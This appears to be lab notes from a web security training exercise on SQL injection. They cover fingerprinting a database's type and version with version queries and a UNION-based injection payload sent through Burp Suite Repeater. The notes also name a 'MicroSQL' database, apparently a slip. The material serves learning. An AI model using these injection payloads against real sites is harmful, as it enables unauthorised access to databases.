## Querying the database type and version

To identify which database the target uses and its version, we can execute a series of queries to see which one works.

### Example Payloads
```
MicroSQL, MySQL:    SELECT @@version
Oracle:             SELECT * FROM v$version
PostgreSQL:         SELECT version()
```

For example, use `' UNION SELECT @@version, 'a'#` to execute on a MySQL database

## Laboratory

**Objective:** Identify which version is running on a MySQL database

**Procedure:**

1. Select one of the categories and intercept the request
2. Send it to Repeater in Burp Suite
3. Identify the number of columns and data types
4. Once you identify the number of columns and data types, use the payload to display the database version:

   ```
   '+UNION+SELECT+@@version,'a'#
   ```

**Version found:** `8.0.42-0ubuntu0.20.04.1`